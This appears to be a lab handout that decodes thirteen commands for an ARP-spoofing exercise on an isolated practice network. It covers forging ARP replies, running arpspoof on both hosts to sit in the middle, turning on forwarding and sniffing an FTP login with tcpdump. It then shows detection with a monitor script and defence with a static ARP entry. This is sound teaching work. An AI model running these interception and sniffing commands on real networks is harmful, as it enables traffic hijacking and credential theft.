# Week 14 · Command sheet: 13 commands, decoded

> Interactive version: [`visual-lesson.html`](visual-lesson.html). Lab use only.

## 🟩 Basic

### 1 · Read the ARP cache

**Run on the victim .30**

```bash
ip neigh
```

| Part | What it does |
|---|---|
| `ip neigh` | the neighbour table: IP address, MAC address, state |

<details><summary>Output</summary>

```text
192.168.56.20 dev enp0s8 lladdr 08:00:27:00:00:20 REACHABLE
192.168.56.1 dev enp0s8 lladdr 0a:00:27:00:00:01 REACHABLE
```

</details>

### 2 · Print a forged reply (sends nothing)

**Run on any Linux box, in the week-14 folder**

```bash
python3 demo/craft_arp.py | head -18
```

| Part | What it does |
|---|---|
| `craft_arp.py` | builds the packet with Scapy and only prints it |
| `op = is-at` | an ARP reply |
| `psrc` | the IP address being claimed |
| `hwsrc` | the MAC the claim points to |

<details><summary>Output</summary>

```text
======================================================================
FORGED ARP REPLY  (the ARP-spoofing lie)
  'is-at': the gateway IP 192.168.56.1 is at the ATTACKER's MAC
======================================================================
###[ Ethernet ]###
  dst       = 08:00:27:00:00:30
  src       = 08:00:27:de:ad:be
  type      = ARP
###[ ARP ]###
     hwtype    = Ethernet (10Mb)
     ptype     = IPv4
     hwlen     = None
     plen      = None
     op        = is-at
     hwsrc     = 08:00:27:de:ad:be
     psrc      = 192.168.56.1
     hwdst     = 08:00:27:00:00:30
     pdst      = 192.168.56.30
```

</details>

### 3 · Look at the sample attack

**Run on any Linux box, in the week-14 folder**

```bash
tshark -r demo/samples/arp-spoof.pcap | head -6
```

| Part | What it does |
|---|---|
| `-r` | read a saved capture |
| `is at` | an ARP reply claiming an address |

<details><summary>Output</summary>

```text
    1   0.000000 0a:00:27:00:00:01 → Broadcast    ARP 42 192.168.56.1 is at 0a:00:27:00:00:01
    2   0.000200 PCSSystemtec_00:00:30 → Broadcast    ARP 42 192.168.56.30 is at 08:00:27:00:00:30
    3   0.000299 PCSSystemtec_00:00:20 → Broadcast    ARP 42 192.168.56.20 is at 08:00:27:00:00:20
    4   0.000423 PCSSystemtec_de:ad:be → PCSSystemtec_00:00:30 ARP 42 192.168.56.1 is at 08:00:27:de:ad:be
    5   0.000518 PCSSystemtec_de:ad:be → 0a:00:27:00:00:01 ARP 42 192.168.56.30 is at 08:00:27:de:ad:be
    6   0.000642 PCSSystemtec_de:ad:be → PCSSystemtec_00:00:30 ARP 42 192.168.56.1 is at 08:00:27:de:ad:be
```

</details>

### 4 · Count the duplicate claims

**Run on any Linux box, in the week-14 folder**

```bash
tshark -r demo/samples/arp-spoof.pcap -Y arp.duplicate-address-detected | wc -l
```

| Part | What it does |
|---|---|
| `-Y` | display filter |
| `arp.duplicate-address-detected` | Wireshark's own warning: one IP, two MACs |

<details><summary>Output</summary>

```text
30
```

</details>

### 5 · Check forwarding

**Run on Kali .10, isolated lab only**

```bash
cat /proc/sys/net/ipv4/ip_forward
```

| Part | What it does |
|---|---|
| `/proc/sys/...` | a live kernel setting |
| `0` | do not forward other people's packets |

<details><summary>Output</summary>

```text
0
```

</details>

## 🟦 Medium

### 6 · Turn forwarding on

**Run on Kali .10, isolated lab only**

```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
```

| Part | What it does |
|---|---|
| `tee` | write to a file that needs root |
| `1` | relay packets, so the victim stays online |

<details><summary>Output</summary>

```text
1
```

</details>

### 7 · Lie to the victim

**Run on Kali .10, isolated lab only**

```bash
sudo arpspoof -i eth1 -t 192.168.56.30 192.168.56.20
```

| Part | What it does |
|---|---|
| `-i eth1` | interface to send on |
| `-t .30` | the target who is lied to |
| `.20` | the address Kali claims to be |

<details><summary>Output</summary>

```text
8:0:27:de:ad:be 8:0:27:0:0:30 0806 42: arp reply 192.168.56.20 is-at 8:0:27:de:ad:be
```

</details>

### 8 · Lie to the server

**Run on Kali .10, isolated lab only**

```bash
sudo arpspoof -i eth1 -t 192.168.56.20 192.168.56.30
```

| Part | What it does |
|---|---|
| `-t .20` | now the server is lied to |
| `.30` | Kali claims to be the victim |

> [!NOTE]
> Run it in a second terminal. Stop both with Ctrl-C: arpspoof then sends the true addresses again.

### 9 · Watch the note change

**Run on the victim .30**

```bash
ip neigh show 192.168.56.20
```

| Part | What it does |
|---|---|
| `show <ip>` | one entry only |
| `lladdr` | link-layer (MAC) address |

<details><summary>Output</summary>

```text
before: 192.168.56.20 dev enp0s8 lladdr 08:00:27:00:00:20 REACHABLE
during: 192.168.56.20 dev enp0s8 lladdr 08:00:27:de:ad:be REACHABLE
```

</details>

### 10 · Capture the login in the middle

**Run on Kali .10, isolated lab only**

```bash
sudo tcpdump -i eth1 -A 'tcp port 21'
```

| Part | What it does |
|---|---|
| `-A` | print packet contents as text |
| `tcp port 21` | FTP control channel only |

<details><summary>Output</summary>

```text
USER anonymous
PASS lab-secret-42
```

</details>

> [!NOTE]
> Two lines picked out of the capture.

## 🟪 Advanced

### 11 · Run the detector

**Run on any Linux box, in the week-14 folder**

```bash
python3 demo/arp_monitor.py demo/samples/arp-spoof.pcap | head -8
```

| Part | What it does |
|---|---|
| `arp_monitor.py` | remembers each IP to MAC pair and alerts on change |

<details><summary>Output</summary>

```text
  learn   192.168.56.1    is-at 0a:00:27:00:00:01
  learn   192.168.56.30   is-at 08:00:27:00:00:30
  learn   192.168.56.20   is-at 08:00:27:00:00:20
  ALERT   192.168.56.1    now claims 08:00:27:de:ad:be  (was 0a:00:27:00:00:01) -- ARP SPOOFING
  ALERT   192.168.56.30   now claims 08:00:27:de:ad:be  (was 08:00:27:00:00:30) -- ARP SPOOFING
  ALERT   192.168.56.1    now claims 08:00:27:de:ad:be  (was 0a:00:27:00:00:01) -- ARP SPOOFING
  ALERT   192.168.56.30   now claims 08:00:27:de:ad:be  (was 08:00:27:00:00:30) -- ARP SPOOFING
  ALERT   192.168.56.1    now claims 08:00:27:de:ad:be  (was 0a:00:27:00:00:01) -- ARP SPOOFING
```

</details>

### 12 · Pin the real address

**Run on the victim .30**

```bash
sudo ip neigh replace 192.168.56.20 lladdr 08:00:27:00:00:20 dev enp0s8 nud permanent
```

| Part | What it does |
|---|---|
| `replace` | add or overwrite an entry |
| `lladdr` | the true MAC |
| `dev` | which card |
| `nud permanent` | Neighbour Unreachability Detection state: never overwritten by ARP |

<details><summary>Output</summary>

```text
192.168.56.20 dev enp0s8 lladdr 08:00:27:00:00:20 PERMANENT
```

</details>

### 13 · Clear the cache

**Run on the victim .30**

```bash
sudo ip neigh flush all
```

| Part | What it does |
|---|---|
| `flush all` | forget learned neighbours so they are asked again |

---

The ARP change, FTP login and static-entry results come from a four-machine practice network built from Linux network namespaces with the lab's addresses, not from your VMs. Kali's MAC is shown as 08:00:27:de:ad:be; yours will differ. The DHCP scene is an illustration and was not run.
